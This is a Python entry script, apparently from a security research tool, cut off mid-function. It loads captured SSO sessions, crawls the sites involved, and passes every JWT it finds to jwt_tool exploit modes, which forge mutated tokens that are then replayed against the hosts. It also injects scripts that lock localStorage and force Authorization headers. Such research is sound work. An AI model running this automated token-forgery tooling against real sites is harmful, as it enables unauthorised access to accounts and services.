#!/usr/bin/env python3
"""
main.py

Main entrypoint with automated SSO login support.

Features:
  * Split into multiple modules for clarity.
  * Uses jwt_tool to generate as many mutated tokens as possible
    with exploit modes that DO NOT need a provided public key (-X a, -X i).
  * Automated login via sso-monitor (optional)
  * As soon as a JWT is seen during crawling, we IMMEDIATELY:
      - replay the original token
      - run jwt_tool
      - replay all mutated tokens
    Then the crawl continues.
"""

from __future__ import annotations

import sys
import os
import argparse
import re
import time
import datetime
import signal
import threading
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FuturesTimeoutError

# Add src/ to path so we can import core modules (config, crawl, attack_runner, etc.)
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'src'))

from typing import Any, Dict, Set, Tuple, Optional, List
from urllib.parse import urlparse
from collections import defaultdict

from playwright.sync_api import sync_playwright

from config import HEADLESS, TIMEOUT_MS, CRAWL_STEPS, is_allowed_host, DATA_DIR, set_host, get_host_data_files
from jwt_utils import decode_jwt_payload, find_jwts_in_request, find_jwts_in_response
from crawl import smart_crawl
from attack_runner import AttackRunner
from logging_setup import setup_logging, get_logger
from sso_login_handler import SSOLoginHandler
import json

# Maximum number of different JWTs to process per path
MAX_JWTS_PER_PATH = 5

# Maximum time (seconds) allowed per host in noauth batch mode before giving up
# This is a hard watchdog to prevent indefinite hangs
MAX_SECONDS_PER_HOST = 300  # 5 minutes


class HostCrawlTimeoutError(BaseException):
    """Raised when a host crawl exceeds the maximum allowed time.
    
    Inherits from BaseException (like KeyboardInterrupt/SystemExit) so that
    generic ``except Exception`` handlers throughout the crawl stack cannot
    accidentally swallow this signal.  Only the dedicated handler in the
    main noauth loop should catch it.
    """
    pass


class ContextWatchdog:
    """
    Watchdog that forcibly kills browser processes after a timeout.

    SIGALRM-based timeouts cannot interrupt Playwright's sync API because it
    uses an internal greenlet bridge — the Python signal handler fires but the
    exception is swallowed inside the C/greenlet call stack and never
    propagates out.

    Calling ``ctx.close()`` from a background thread also deadlocks because
    Playwright's sync API serializes all operations through a single greenlet
    bridge — the main thread holds the bridge lock while waiting, and
    ``ctx.close()`` from the watchdog thread also needs that lock.

    This watchdog solves the problem by **killing the Chrome browser
    processes directly** with ``SIGKILL``, bypassing Playwright's API
    entirely.  When Chrome dies, the Playwright driver's pipe breaks,
    and the blocked main-thread call returns immediately with an error.

    Usage::

        ctx = browser.new_context(...)
        with ContextWatchdog(ctx, seconds=300, browser=browser, logger=logger):
            do_crawl(ctx, ...)
    """

    def __init__(self, ctx, seconds: int, host: str = "", browser=None, logger=None):
        self.ctx = ctx
        self.seconds = seconds
        self.host = host
        self.browser = browser
        self.logger = logger
        self._cancelled = threading.Event()
        self._fired = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def _kill_chrome_processes(self):
        """Kill Chrome *browser* processes only — not the Playwright Node driver.

        The previous ``pgrep -f 'chrome.*playwright'`` pattern also matched
        the Node.js Playwright driver process (whose command line contains
        paths like ``.cache/ms-playwright/chromium-.../chrome``).  Killing
        that driver causes the entire Python process to receive SIGKILL
        (exit-code 137) and the worker never recovers.

        We now use ``pgrep -x chrome`` which matches only the actual Chrome
        browser binary (exact program name) *without* matching the Node
        process.  As a safety-net we also exclude our own PID and the
        Playwright driver PID (the browser object's internal ``_impl_obj``
        exposes the channel's process).
        """
        import subprocess
        try:
            my_pid = os.getpid()

            # --- Strategy 1: find Chrome children of the Playwright driver ---
            # The Playwright Node.js driver is a direct child of our Python
            # process.  Chrome processes are children of that driver.
            # Walk /proc to find chrome processes whose ancestor is us.
            result = subprocess.run(
                ['pgrep', '-x', 'chrome'],
                capture_output=True, text=True, timeout=3,
            )
            pids = [int(p) for p in result.stdout.strip().split('\n') if p.strip()]

            # Filter: keep only PIDs that are NOT our own process and NOT
            # the Playwright Node.js driver (which is a direct child of us
            # and has "node" in its cmdline).
            chrome_pids = []
            for pid in pids:
                if pid == my_pid:
                    continue
                try:
                    cmdline_path = f"/proc/{pid}/cmdline"
                    with open(cmdline_path, 'rb') as f:
                        cmdline = f.read().decode('utf-8', errors='replace')
                    # Skip the Node.js playwright driver
                    if 'node' in cmdline.lower() and 'playwright' in cmdline.lower():
                        if self.logger:
                            self.logger.debug(f"[watchdog] Skipping Playwright driver PID {pid}")
                        continue
                    chrome_pids.append(pid)
                except (FileNotFoundError, PermissionError):
                    # Process may have already exited
                    chrome_pids.append(pid)

            if chrome_pids:
                if self.logger:
                    self.logger.error(f"[watchdog] Killing {len(chrome_pids)} Chrome browser processes: {chrome_pids}")
                for pid in chrome_pids:
                    try:
                        os.kill(pid, signal.SIGKILL)
                    except ProcessLookupError:
                        pass
                    except Exception as e:
                        if self.logger:
                            self.logger.debug(f"[watchdog] Failed to kill PID {pid}: {e}")
            else:
                if self.logger:
                    self.logger.warning("[watchdog] No Chrome browser processes found to kill")
        except Exception as e:
            if self.logger:
                self.logger.error(f"[watchdog] Error killing Chrome processes: {e}")

    def _watchdog_run(self):
        """Background thread: wait *seconds*, then nuke the browser processes."""
        if self._cancelled.wait(timeout=self.seconds):
            return  # cancelled before timeout
        self._fired.set()
        if self.logger:
            self.logger.error(
                f"[watchdog] Host {self.host} exceeded {self.seconds}s — "
                f"killing browser processes"
            )
        self._kill_chrome_processes()

    def __enter__(self):
        self._thread = threading.Thread(
            target=self._watchdog_run, daemon=True,
            name=f"watchdog-{self.host}",
        )
        self._thread.start()
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        self._cancelled.set()              # tell the thread to stop
        if self._thread is not None:
            self._thread.join(timeout=2)   # wait briefly for clean exit
        return False                       # don't suppress exceptions

    @property
    def timed_out(self) -> bool:
        return self._fired.is_set()


def _log_storage_state_details(storage_state, logger):
    """Log detailed information about the storage state before applying it."""
    try:
        cookies = storage_state.get('cookies', [])
        origins = storage_state.get('origins', [])
        
        logger.info(f"Storage state contains {len(cookies)} cookie(s) and {len(origins)} origin(s)")
        
        for cookie in cookies:
            name = cookie.get('name', '')
            domain = cookie.get('domain', '')
            path = cookie.get('path', '')
            secure = cookie.get('secure', False)
            httpOnly = cookie.get('httpOnly', False)
            value_preview = cookie.get('value', '')[:50]
            logger.debug(f"  Cookie: {name} (domain={domain}, path={path}, secure={secure}, httpOnly={httpOnly})")
            logger.debug(f"    → value preview: {value_preview}...")
        
        for origin in origins:
            origin_url = origin.get('origin', '')
            localStorage = origin.get('localStorage', [])
            sessionStorage = origin.get('sessionStorage', [])
            indexedDB = origin.get('indexedDB', [])
            
            logger.info(f"  Origin: {origin_url}")
            logger.info(f"    - localStorage: {len(localStorage)} entries")
            for entry in localStorage[:5]:  # Log first 5 entries
                logger.debug(f"      * {entry.get('name', '')}: {entry.get('value', '')[:60]}...")
            if len(localStorage) > 5:
                logger.debug(f"      ... and {len(localStorage) - 5} more")
            
            if sessionStorage:
                logger.info(f"    - sessionStorage: {len(sessionStorage)} entries")
            if indexedDB:
                logger.info(f"    - indexedDB: {len(indexedDB)} entries")
    except Exception as e:
        logger.warning(f"Error logging storage state details: {e}")


def _reinject_storage_after_page_load(page, storage_state, logger):
    """
    Re-inject localStorage values AFTER the page loads.
    
    CRITICAL: The page's initialization JavaScript can overwrite localStorage values
    that we injected before page load. This function:
    1. Restores the authenticated state AFTER the page has finished initializing
    2. Locks the restored keys to prevent further modification by page scripts
    
    Works generically across all websites by protecting any keys that were in the 
    original saved state.
    
    Args:
        page: Playwright page object
        storage_state: StorageState dict with localStorage data to restore
        logger: Logger instance
    """
    try:
        if "origins" not in storage_state or not storage_state["origins"]:
            logger.debug("No origins data found in storage state for re-injection")
            return
        
        for origin in storage_state["origins"]:
            localStorage_entries = origin.get("localStorage", [])
            
            if not localStorage_entries:
                continue
            
            try:
                # Convert storage_state format to plain key-value object
                local_storage_obj = {}
                for entry in localStorage_entries:
                    key = entry.get("name", "")
                    value = entry.get("value", "")
                    if key:
                        local_storage_obj[key] = value
                
                # Use the locked script for re-injection too
                reinject_script = _create_locked_storage_script(local_storage_obj)
                
                # Safety: check if page is in a stable state before evaluating
                try:
                    page.evaluate("() => document.readyState")
                except Exception:
                    logger.debug("Page not ready for storage re-injection, skipping")
                    continue
                
                page.evaluate(reinject_script)
                logger.info(f"✓ Re-injected localStorage after page initialization")
                
                # Verify at least one auth-related key is present
                try:
                    keys_to_check = [k for k in local_storage_obj.keys() 
                                    if any(x in k.lower() for x in ['token', 'auth', 'user', 'session'])]
                    if keys_to_check:
                        present_keys = []
                        for key in keys_to_check:
                            value = page.evaluate(f"() => localStorage.getItem({json.dumps(key)})")
                            if value:
                                present_keys.append(key)
                        
                        if present_keys:
                            logger.info(f"✓ Authentication key verified in localStorage: {present_keys[0]}")
                        else:
                            logger.warning(f"⚠ Authentication key missing after re-injection!")
                except Exception as check_err:
                    logger.debug(f"Could not verify auth key: {check_err}")
                
            except Exception as e:
                logger.warning(f"⚠ Failed to re-inject storage: {e}")
                import traceback
                logger.debug(f"  Traceback: {traceback.format_exc()}")
                
    except Exception as e:
        logger.error(f"✗ Error in storage re-injection: {e}")
        import traceback
        logger.debug(f"Traceback: {traceback.format_exc()}")


def _verify_storage_loaded(ctx, page, current_url, logger):
    """Verify that storage was loaded properly after navigation."""
    try:
        # Check cookies in context
        cookies = ctx.cookies()
        logger.info(f"✓ Context has {len(cookies)} cookie(s)")
        for cookie in cookies[:5]:
            logger.debug(f"  - {cookie.get('name')}: {cookie.get('value', '')[:50]}...")
        
        # Check localStorage from page context
        try:
            local_storage = page.evaluate("() => ({ ...localStorage })")
            logger.info(f"✓ Page localStorage has {len(local_storage)} entry(ies)")
            for key, value in list(local_storage.items())[:5]:
                logger.debug(f"  - {key}: {value[:60]}..." if value else f"  - {key}: (empty)")
            
            # Check for authentication tokens specifically
            tokens = [k for k in local_storage.keys() if 'token' in k.lower()]
            if tokens:
                logger.info(f"✓ Found {len(tokens)} token-like key(s): {tokens}")
                for token_key in tokens:
                    value = local_storage.get(token_key, '')[:80]
                    logger.debug(f"  - {token_key}: {value}...")
            else:
                logger.warning(f"⚠ No token-like keys found in localStorage")
                
        except Exception as e:
            # SecurityError is expected when page is on about:blank or a restricted origin
            if "SecurityError" in str(e) or "about:blank" in page.url:
                logger.debug(f"localStorage not accessible (expected for {page.url}): {e}")
            else:
                logger.warning(f"Could not access localStorage from page: {e}")
        
        # Check if page considers itself authenticated
        try:
            user_info = page.evaluate("() => (window.__user__ || localStorage.getItem('user') || JSON.stringify({status: 'unknown'}))")
            logger.debug(f"  Page user info: {user_info[:100] if user_info else 'none'}")
        except Exception:
            pass
            
    except Exception as e:
        logger.error(f"✗ Error verifying storage loaded: {e}")


def _inject_and_lock_storage(page, storage_state, logger):
    """
    Inject localStorage values into page and protect them from being overwritten.
    Simple and generic - works for any website.
    
    Args:
        page: Browser page
        storage_state: StorageState dict with localStorage data
        logger: Logger instance
    """
    try:
        if not storage_state or "origins" not in storage_state:
            logger.warning("⚠ No storage state to inject")
            return
        
        for origin_data in storage_state["origins"]:
            local_storage_obj = {}
            for entry in origin_data.get("localStorage", []):
                name = entry.get("name", "")
                value = entry.get("value", "")
                # Remove quotes if present
                if isinstance(value, str) and value.startswith('"') and value.endswith('"'):
                    value = value[1:-1]
                local_storage_obj[name] = value
            
            if not local_storage_obj:
                continue
            
            # Create script to inject localStorage
            storage_json = json.dumps(local_storage_obj)
            inject_script = f"""
            (function() {{
                const storageData = {storage_json};
                
                // Clear existing localStorage
                localStorage.clear();
                
                // Inject all values
                for (const [key, value] of Object.entries(storageData)) {{
                    try {{
                        localStorage.setItem(key, value);
                    }} catch (e) {{
                        console.warn('[StorageInject] Failed to set ' + key + ': ' + e.message);
                    }}
                }}
                
                console.log('[StorageInject] Injected ' + Object.keys(storageData).length + ' localStorage items');
            }})();
            """
            
            page.evaluate(inject_script)
            logger.info(f"✓ Injected localStorage with {len(local_storage_obj)} items")
            
    except Exception as e:
        logger.error(f"✗ Failed to inject storage: {e}")
        import traceback
        logger.debug(traceback.format_exc())


def _create_locked_storage_script(local_storage_obj: dict) -> str:
    """
    Create a JavaScript snippet that injects and locks localStorage values.
    
    This script:
    1. Sets localStorage values from the saved state
    2. Intercepts localStorage.setItem() to prevent modification of auth keys
    3. Extracts JWT and stores it globally  
    4. CRITICAL: Overrides window.fetch to force use of stored token in all requests
    5. Works generically across all websites
    
    Args:
        local_storage_obj: Dictionary of key-value pairs to store
        
    Returns:
        JavaScript code as a string
    """
    local_storage_json = json.dumps(local_storage_obj)
    
    # Generic: find the first JWT-like token value in localStorage.
    # Matches any key whose value starts with 'eyJ' (JWT header) or whose
    # key name contains a common auth keyword.
    stored_token_value = None
    _auth_keywords = ('token', 'auth', 'jwt', 'session', 'bearer', 'access')
    for key, value in local_storage_obj.items():
        if not isinstance(value, str):
            continue
        clean = value.strip('"') if value.startswith('"') else value
        if clean.startswith('eyJ') or any(kw in key.lower() for kw in _auth_keywords):
            stored_token_value = clean
            break

    # Pass token as JSON string to JavaScript
    token_json = json.dumps(stored_token_value) if stored_token_value else "null"
    
    script = f"""
    (function() {{
        try {{
            const localStorageData = {local_storage_json};
            const storedToken = {token_json};
            const protectedKeys = new Set(Object.keys(localStorageData));
            
            // 1. Inject all localStorage values
            for (const [key, value] of Object.entries(localStorageData)) {{
                try {{
                    localStorage.setItem(key, value);
                    console.log('[StorageLock] Injected: ' + key);
                }} catch (e) {{
                    console.warn('[StorageLock] Failed to set ' + key + ':', e.message);
                }}
            }}
            
            // Make token available globally
            window.__storedToken = storedToken;
            if (storedToken) {{
                console.log('[TokenFix] Stored valid token ready for injection');
            }}
            
            // 2. Lock localStorage keys against modification
            const originalSetItem = localStorage.setItem;
            const originalRemoveItem = localStorage.removeItem;
            const originalClear = localStorage.clear;
            
            localStorage.setItem = function(key, value) {{
                if (protectedKeys.has(key)) {{
                    const currentValue = localStorage.getItem(key);
                    if (currentValue !== value) {{
                        console.warn('[StorageLock] Blocked attempt to modify protected key: ' + key);
                        try {{
                            originalSetItem.call(this, key, currentValue);
                        }} catch (e) {{}}
                    }}
                    return;
                }}
                originalSetItem.call(this, key, value);
            }};
            
            localStorage.removeItem = function(key) {{
                if (protectedKeys.has(key)) {{
                    console.warn('[StorageLock] Blocked attempt to remove protected key: ' + key);
                    return;
                }}
                originalRemoveItem.call(this, key);
            }};
            
            localStorage.clear = function() {{
                console.warn('[StorageLock] Blocked attempt to clear localStorage');
                return;
            }};
            
            // 3. CRITICAL: Override fetch to FORCE Authorization header with stored token
            // Only inject on same-origin requests to avoid credential leakage
            const currentOrigin = window.location.origin;
            const originalFetch = window.fetch;
            window.fetch = function(resource, init) {{
                try {{
                    let url = typeof resource === 'string' ? resource : (resource.url || '');

                    // Only inject auth header for same-origin requests
                    let isSameOrigin = false;
                    try {{
                        if (url.startsWith('/') || url.startsWith(currentOrigin)) {{
                            isSameOrigin = true;
                        }} else {{
                            isSameOrigin = new URL(url).origin === currentOrigin;
                        }}
                    }} catch (e) {{
                        isSameOrigin = url.startsWith('/');
                    }}

                    if (storedToken && isSameOrigin) {{
                        // Ensure init exists
                        if (!init) {{
                            init = {{}};
                        }}

                        // Build headers object from existing headers
                        let headers = init.headers || {{}};
                        if (headers instanceof Headers) {{
                            let headersObj = {{}};
                            headers.forEach(function(v, k) {{ headersObj[k] = v; }});
                            headers = headersObj;
                        }}

                        headers['Authorization'] = 'Bearer ' + storedToken;
                        init.headers = headers;
                        console.log('[TokenFix] SET Authorization header for: ' + url.substring(0, 80));
                    }}

                    // Always pass URL as string to avoid Request.url read-only issue
                    return originalFetch.call(this, url, init);
                }} catch (e) {{
                    console.warn('[TokenFix] Fetch error: ' + e.message);
                    return originalFetch.call(this, resource, init);
                }}
            }};

            // 4. Override XMLHttpRequest to set Authorization header
            // Set the header in the overridden open(), after calling the original,
            // because setRequestHeader must be called between open() and send().
            const originalOpen = XMLHttpRequest.prototype.open;
            const originalSetRequestHeader = XMLHttpRequest.prototype.setRequestHeader;
            XMLHttpRequest.prototype.open = function(method, url) {{
                const result = originalOpen.apply(this, arguments);
                // Inject auth header right after open() (valid state for setRequestHeader)
                if (storedToken) {{
                    try {{
                        // Only inject for same-origin requests
                        let isSameOrigin = false;
                        try {{
                            const urlStr = String(url);
                            if (urlStr.startsWith('/') || urlStr.startsWith(currentOrigin)) {{
                                isSameOrigin = true;
                            }} else {{
                                isSameOrigin = new URL(urlStr).origin === currentOrigin;
                            }}
                        }} catch (e) {{
                            isSameOrigin = String(url).startsWith('/');
                        }}
                        if (isSameOrigin) {{
                            originalSetRequestHeader.call(this, 'Authorization', 'Bearer ' + storedToken);
                            console.log('[TokenFix] XHR Authorization header set for: ' + String(url).substring(0, 80));
                        }}
                    }} catch (e) {{
                        console.warn('[TokenFix] XHR header error: ' + e.message);
                    }}
                }}
                return result;
            }};

            const originalSend = XMLHttpRequest.prototype.send;
            XMLHttpRequest.prototype.send = function(data) {{
                return originalSend.call(this, data);
            }};
            
            console.log('[StorageLock] Protected ' + protectedKeys.size + ' keys');
            console.log('[TokenFix] Authorization header injection active');
        }} catch (e) {{
            console.warn('[StorageLock] Setup error: ' + e.message);
        }}
    }})();
    """
    return script


def _inject_storage_init_script(ctx, storage_state, logger):
    """
    Add an init script to inject localStorage values BEFORE page JavaScript runs.
    
    This ensures that authentication tokens stored in localStorage are available
    immediately when the page's JavaScript executes, preventing race conditions
    where the page checks for authentication before localStorage is ready.
    
    CRITICAL: Handles origin variations (with/without www) since localStorage is 
    origin-specific. A page at https://windy.com cannot access localStorage from 
    https://www.windy.com - they are separate origins!
    
    **GENERALIZATION FIX**: Uses localStorage key locking to prevent page JavaScript
    from modifying injected auth values. Works across all websites without requiring
    site-specific knowledge of token formats or claim structures.
    
    Args:
        ctx: Playwright BrowserContext
        storage_state: StorageState dict with 'origins' containing localStorage data
        logger: Logger instance
    """
    try:
        # Build localStorage JS injection code
        if "origins" not in storage_state or not storage_state["origins"]:
            logger.debug("No origins data found in storage state")
            return
        
        for origin in storage_state["origins"]:
            origin_url = origin.get("origin", "")
            localStorage_entries = origin.get("localStorage", [])
            
            if not localStorage_entries:
                logger.debug(f"No localStorage entries for origin: {origin_url}")
                continue
            
            try:
                # Convert storage_state format to plain key-value object
                local_storage_obj = {}
                for entry in localStorage_entries:
                    key = entry.get("name", "")
                    value = entry.get("value", "")
                    if key:
                        local_storage_obj[key] = value
                
                # add_init_script is context-wide — it runs on every page
                # regardless of origin, so no per-origin registration is needed
                origin_init_script = _create_locked_storage_script(local_storage_obj)
                ctx.add_init_script(origin_init_script)
                logger.info(f"✓ Added protected localStorage init script for origin {origin_url}")
                logger.debug(f"  Keys protected: {list(local_storage_obj.keys())}")
                
            except Exception as e:
                logger.warning(f"⚠ Failed to add init script for origin {origin_url}: {e}")
                import traceback
                logger.debug(f"  Traceback: {traceback.format_exc()}")
            
    except Exception as e:
        logger.error(f"✗ Error injecting storage init script: {e}")
        logger.debug(f"Exception type: {type(e)}")
        import traceback
        logger.debug(f"Traceback: {traceback.format_exc()}")


def _generate_origin_variations(origin_url: str) -> list:
    """
    Generate all common variations of an origin URL.
    
    Since localStorage is origin-specific, pages can access localStorage from:
    - The exact origin (https://www.example.com)
    - The domain without www (https://example.com)
    - Both http and https variants
    
    Args:
        origin_url: Original origin URL (e.g., "https://www.example.com")
        
    Returns:
        List of origin variation URLs to inject scripts for
    """
    from urllib.parse import urlparse
    
    variations = [origin_url]  # Always include the original
    
    try:
        parsed = urlparse(origin_url)
        scheme = parsed.scheme or "https"
        netloc = parsed.netloc or ""
        
        if not netloc:
            return variations
        
        # Generate www and non-www variants
        if netloc.startswith("www."):
            # Has www - add without www variant
            netloc_without_www = netloc[4:]  # Remove 'www.'
            variations.append(f"{scheme}://{netloc_without_www}")
        else:
            # No www - add with www variant  
            netloc_with_www = f"www.{netloc}"
            variations.append(f"{scheme}://{netloc_with_www}")
        
        # Generate alternate scheme (http <-> https)
        alternate_scheme = "http" if scheme == "https" else "https"
        for var in list(variations):  # Copy list to avoid modifying while iterating
            var_parsed = urlparse(var)
            alt_var = f"{alternate_scheme}://{var_parsed.netloc}"
            if alt_var not in variations:
                variations.append(alt_var)
        
        # Remove duplicates while preserving order
        seen = set()
        unique_variations = []
        for var in variations:
            if var not in seen:
                unique_variations.append(var)
                seen.add(var)
        
        return unique_variations
        
    except Exception as e:
        # If parsing fails, just return the original
        return variations



def process_single_task(
    task_id: str,
    sso_server: str,
    sso_username: str,
    sso_password: str,
    idp_username: Optional[str],
    idp_password: Optional[str],
    browser,
    logger,
    reRunLoginTrace: bool = True,
    login_mode: str = "automatic",
    direct_host: Optional[str] = None,
) -> None:
    """
    Process a single landscape analysis task: login trace, crawl, and attack.
    
    Args:
        task_id: Landscape analysis task ID
        sso_server: SSO monitor server address
        sso_username: SSO monitor admin username
        sso_password: SSO monitor admin password
        idp_username: IDP username for login
        idp_password: IDP password for login
        browser: Playwright browser instance
        logger: Logger instance
        reRunLoginTrace: Whether to re-run login trace analysis
        login_mode: "automatic" (use sso-monitor) or "manual" (manual browser login)
        direct_host: Direct host URL for manual mode (bypasses sso-monitor lookup)
    """
    logger.info(f"\n{'='*60}")
    logger.info(f"Processing task: {task_id}")
    logger.info(f"Login mode: {login_mode}")
    logger.info(f"{'='*60}\n")
    
    # Route to appropriate login handler
    if login_mode.lower() == "manual":
        _process_manual_login(
            task_id, sso_server, sso_username, sso_password, browser, logger, direct_host=direct_host
        )
    else:
        _process_automatic_login(
            task_id, sso_server, sso_username, sso_password,
            idp_username, idp_password, browser, logger, reRunLoginTrace
        )


def _process_automatic_login(
    task_id: str,
    sso_server: str,
    sso_username: str,
    sso_password: str,
    idp_username: Optional[str],
    idp_password: Optional[str],
    browser,
    logger,
    reRunLoginTrace: bool = True,
) -> None:
    """
    Process login using sso-monitor automated login.
    
    Run login via sso-monitor using the provided task_id
    """
    logger.info(f"Initializing automated login via sso-monitor with task_id: {task_id}")
    
    login_handler = SSOLoginHandler(
        server_addr=sso_server,
        admin_username=sso_username,
        admin_password=sso_password,
        idp_username=idp_username,
        idp_password=idp_password,
    )
    
    host_storage_map = login_handler.run_login_trace_analysis(task_id, reRunLoginTrace=reRunLoginTrace)
    
    if not host_storage_map:
        logger.warning(f"No session data available from landscape analysis task_id: {task_id}")
        logger.warning("Skipping this task")
        return
    
    logger.info(f"Automated login successful for {len(host_storage_map)} host(s)")
    for host in host_storage_map.keys():
        logger.info(f"  - {host}")
    
    hosts_to_test = list(host_storage_map.keys())
    logger.info(f"Testing {len(hosts_to_test)} host(s) from landscape analysis")
    
    # Process each host
    for target_host in hosts_to_test:
        logger.info(f"\n{'='*60}")
        logger.info(f"Processing host: {target_host}")
        logger.info(f"{'='*60}\n")
        
        # Initialize host configuration
        set_host(target_host)
        
        # Reinitialize logging for this domain (logs go to data/<domain>/execution.log)
        logger = setup_logging()
        
        # Retrieve storage files from host_storage_map
        from sso_monitor import SSOMonitor
        monitor = SSOMonitor(sso_server, sso_username, sso_password)
        
        storage_files = host_storage_map.get(target_host)
        if not storage_files:
            logger.error(f"✗ No storage files for {target_host}")
            logger.warning(f"⚠ Skipping host {target_host} - no storage files available")
            continue
        
        # Get storage state using get_storage_file
        # storage_files is List[str] of object names from login-trace-storage-state bucket
        logger.debug(f"storage_files: {storage_files}")
        
        #I check in the docker container and the last one is the most recent
        storage_file = storage_files[-1]
        logger.info(f"Loading storage state from file: {storage_file} (most recent of {len(storage_files)})")
        storage_state = monitor.get_storage_file("login-trace-storage-state", storage_file)
        logger.debug(f"storage_state keys: {list(storage_state.keys())}")
        logger.debug(f"storage_state content: {storage_state}")
        #Print cookies for debugging
        if "cookies" in storage_state:
            for cookie in storage_state["cookies"]:
                logger.debug(f"  - {cookie.get('name')}: {cookie.get('value', '')[:50]}")
        
        if not storage_state:
            logger.error(f"✗ Failed to load storage state")
            logger.warning(f"⚠ Skipping host {target_host} - failed to load storage state")
            continue
        
        logger.info(f"✓ Loaded session for {target_host}")
        
        # Create context with storage state (Playwright handles everything automatically)
        # Try to create context, but catch any errors (some sites hang on context creation)
        logger.info(f"Creating browser context with storage state...")
        try:
            _log_storage_state_details(storage_state, logger)
            ctx = browser.new_context(storage_state=storage_state)
            # CRITICAL FIX: Inject localStorage init script BEFORE page JavaScript runs
            # This ensures authentication tokens are available to the page immediately
            _inject_storage_init_script(ctx, storage_state, logger)
            page = ctx.new_page()
        except Exception as e:
            logger.error(f"✗ Error creating browser context: {e}")
            logger.warning(f"⚠ Skipping host {target_host} - failed to create context")
            continue
        
        page.set_default_navigation_timeout(TIMEOUT_MS)
        
        # Extract all origins from storage_state
        origins = []
        if "origins" in storage_state and storage_state["origins"]:
            origins = [org.get("origin") for org in storage_state["origins"] if org.get("origin")]
        
        if not origins:
            logger.warning(f"⚠ No origins found in storage_state for {target_host} (will use cookies and crawl from target_host)")
        else:
            logger.info(f"Found {len(origins)} origin(s) to crawl: {origins}")
        
        # Add www domain as first origin if not already present
        if target_host.startswith('www.'):
            www_domain = f"https://{target_host}"
        else:
            www_domain = f"https://www.{target_host}"
        
        if www_domain not in origins:
            origins.insert(0, www_domain)
            logger.info(f"Added www domain as first origin: {www_domain}")
        else:
            logger.info(f"www domain already in origins: {www_domain}")
        
        # Add subdomains from cookie domains as crawl origins
        # Subdomains like id.atlassian.com often host auth/JWT endpoints
        if storage_state and "cookies" in storage_state:
            cookie_domains = set()
            for cookie in storage_state["cookies"]:
                domain = cookie.get("domain", "").lstrip(".")
                if domain:
                    cookie_domains.add(domain)
            for cookie_domain in sorted(cookie_domains):
                if cookie_domain == target_host or not cookie_domain.endswith("." + target_host):
                    continue
                if cookie_domain.startswith("www."):
                    continue  # already handled above
                subdomain_url = f"https://{cookie_domain}"
                if subdomain_url not in origins:
                    origins.append(subdomain_url)
                    logger.info(f"✓ Added subdomain origin from cookies: {subdomain_url}")
            # Also add bare base domain
            base_domain_url = f"https://{target_host}"
            if base_domain_url not in origins:
                origins.append(base_domain_url)
                logger.info(f"✓ Added base domain to crawl: {base_domain_url}")
        
        # Validate origins list is not empty
        if not origins:
            logger.error(f"✗ No origins available after adding www domain")
            ctx.close()
            continue
        
        logger.info(f"Updated origins list ({len(origins)} total): {origins}")
        
        # Verify storage was loaded properly before crawling
        if origins:
            _verify_storage_loaded(ctx, page, origins[0], logger)
        
        # Perform the crawl and attack for this host (pass storage_state for re-injection)
        _crawl_and_attack_host(ctx, page, origins, target_host, logger, storage_state=storage_state)
        ctx.close()


def _process_manual_login(
    task_id: str,
    sso_server: str,
    sso_username: str,
    sso_password: str,
    browser,
    logger,
    direct_host: Optional[str] = None,
) -> None:
    """
    Process login using manual browser interaction with sso-monitor tasks.
    
    For each host from sso-monitor landscape analysis:
    1. Fetch the login URL from sso-monitor
    2. Open non-headless browser
    3. Wait for user to manually log in (or load saved state)
    4. Capture session and perform crawling/attacking
    
    Args:
        task_id: Landscape analysis task ID (single or comma-separated, or 'last:N')
        sso_server: SSO monitor server address
        sso_username: SSO monitor admin username
        sso_password: SSO monitor admin password
        browser: Playwright browser instance
        logger: Logger instance
        direct_host: Direct host URL to process (bypasses sso-monitor lookup)
    """
    from sso_monitor import SSOMonitor
    
    # If direct_host is provided, skip sso-monitor lookup
    if direct_host:
        logger.info(f"\n{'='*60}")
        logger.info(f"Manual Login Mode - Direct Host")
        logger.info(f"{'='*60}\n")
        
        # Validate and normalize the host URL
        if not direct_host.startswith("http"):
            direct_host = f"https://{direct_host}"
        
        try:
            parsed = urlparse(direct_host)
            target_host = parsed.netloc.replace("www.", "")
        except Exception as e:
            logger.error(f"✗ Invalid host URL: {e}")
            return
        
        logger.info(f"✓ Target host: {target_host}")
        logger.info(f"✓ Target URL: {direct_host}")
        
        # Initialize host configuration
        set_host(target_host)
        
        # Reinitialize logging for this domain (logs go to data/<domain>/execution.log)
        logger = setup_logging()
        
        # Process single host
        try:
            # Check if storage state exists for this domain
            domain_formatted = target_host.replace(".", "_")
            # Use relative path first, then absolute for Docker compatibility
            storage_state_path = f"saved_state/local_storage_login_data/{domain_formatted}/state.json"
            if not os.path.exists(storage_state_path):
                storage_state_path = f"/app/saved_state/local_storage_login_data/{domain_formatted}/state.json"
            storage_state = None
            
            if os.path.exists(storage_state_path):
                try:
                    logger.info(f"✓ Found saved authentication state for {target_host}")
                    with open(storage_state_path, 'r') as f:
                        storage_state = json.load(f)
                    logger.info(f"✓ Loading stored login credentials")
                except Exception as e:
                    logger.warning(f"⚠ Failed to load storage state: {e}")
                    storage_state = None
            
            # Create context with or without storage state
            if storage_state:
                logger.info(f"Creating context with saved session state...")
                # Log stored state details before applying
                _log_storage_state_details(storage_state, logger)
                ctx = browser.new_context(storage_state=storage_state)
                # CRITICAL FIX: Inject localStorage init script BEFORE page JavaScript runs
                # This ensures authentication tokens are available to the page immediately
                _inject_storage_init_script(ctx, storage_state, logger)
            else:
                logger.warning(f"⚠ No saved login found. You will need to log in manually.")
                logger.warning(f"   Expected path: {storage_state_path}")
                ctx = browser.new_context()
            
            page = ctx.new_page()
            page.set_default_navigation_timeout(TIMEOUT_MS)
            
            # CRITICAL: Extract origins from storage_state FIRST
            # localStorage is origin-specific, so we MUST navigate to the exact origin
            # where localStorage was saved (e.g., https://app.docker.com not https://docker.com)
            origins = []
            if storage_state and "origins" in storage_state:
                origins = [org.get("origin") for org in storage_state["origins"] if org.get("origin")]
                if origins:
                    logger.info(f"✓ Found stored origins from storage_state: {origins}")
            
            if not origins:
                # Fall back to direct_host if no stored origins
                origins = [direct_host]
                logger.info(f"⚠ No stored origins found, using direct_host: {direct_host}")
            else:
                # If we have origins from storage_state, ALSO add the base domain
                # This ensures we crawl both subdomains (e.g., app.docker.com) and the base domain (docker.com)
                cookie_domains = set()
                if storage_state and "cookies" in storage_state:
                    for cookie in storage_state["cookies"]:
